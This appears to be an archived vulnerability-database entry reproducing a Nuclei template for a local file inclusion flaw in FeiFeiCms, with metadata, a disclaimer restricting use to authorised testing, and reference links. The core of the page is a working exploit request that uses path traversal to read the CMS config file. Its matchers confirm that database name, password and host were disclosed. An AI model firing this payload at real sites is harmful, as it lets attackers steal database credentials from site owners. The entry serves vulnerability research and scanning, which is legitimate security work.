---
title: 'feifeicms-lfr: FeiFeiCms - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: feifeicms-lfr
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/feifeicms-lfr.yaml
biupoc_url: https://poc.biu.life/ti/pYs625tp6SxAz6Ml0Q-pcN9G06XtjbO9OQUwITFo3rDCwIxxLlKEimdudLuavaa8NmyiZmspWzAEROpIok-E7o55TPDa
references:
- https://brightsec.com/blog/local-file-inclusion-lfi/
- https://www.invicti.com/learn/local-file-inclusion-lfi
- https://hackviser.com/tactics/pentesting/web/lfi-rfi
- https://www.acunetix.com/blog/articles/local-file-inclusion-lfi/
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/File%20Inclusion/README.md
- https://outpost24.com/blog/from-local-file-inclusion-to-remote-code-execution-part-1/
- https://www.exploit-db.com/exploits/10948
- https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/07-Input_Validation_Testing/11.1-Testing_for_Local_File_Inclusion
- https://www.wordfence.com/blog/2025/10/how-to-find-local-file-inclusion-lfi-vulnerabilities-in-wordpress-plugins-and-themes/
- https://www.indusface.com/learning/file-inclusion-attacks-lfi-rfi/
---

# feifeicms-lfr: FeiFeiCms - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pYs625tp6SxAz6Ml0Q-pcN9G06XtjbO9OQUwITFo3rDCwIxxLlKEimdudLuavaa8NmyiZmspWzAEROpIok-E7o55TPDa) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：feifeicms-lfr
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FeiFeiCms is vulnerable to local file inclusion.

## PoC

```yaml
id: feifeicms-lfr

info:
  name: FeiFeiCms - Local File Inclusion
  author: princechaddha
  severity: high
  description: FeiFeiCms is vulnerable to local file inclusion.
  reference:
    - https://www.cnblogs.com/jinqi520/p/10202615.html
    - https://gitee.com/daicuo/feifeicms
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: feifeicms,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php?s=Admin-Data-down&id=../../Conf/config.php"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "<?php"
          - "db_name"
          - "db_pwd"
          - "db_host"
        condition: and
        part: body
# digest: 4b0a00483046022100fe99c461f94c006240fd6bfc917bdfa191f30882c4d339098a06713a1a9df1a6022100d31a4d5a887e7caadf93b05b5e66443aa52485f56b561d972674d037a8e3e211:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_feifeicms-lfr-feifeicms-local-file-inclusion.yaml`](../../pocs/2025/2025_feifeicms-lfr-feifeicms-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/feifeicms-lfr.yaml
- https://brightsec.com/blog/local-file-inclusion-lfi/
- https://www.invicti.com/learn/local-file-inclusion-lfi
- https://hackviser.com/tactics/pentesting/web/lfi-rfi
- https://www.acunetix.com/blog/articles/local-file-inclusion-lfi/
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/File%20Inclusion/README.md
- https://outpost24.com/blog/from-local-file-inclusion-to-remote-code-execution-part-1/
- https://www.exploit-db.com/exploits/10948
- https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/07-Input_Validation_Testing/11.1-Testing_for_Local_File_Inclusion
- https://www.wordfence.com/blog/2025/10/how-to-find-local-file-inclusion-lfi-vulnerabilities-in-wordpress-plugins-and-themes/
- https://www.indusface.com/learning/file-inclusion-attacks-lfi-rfi/
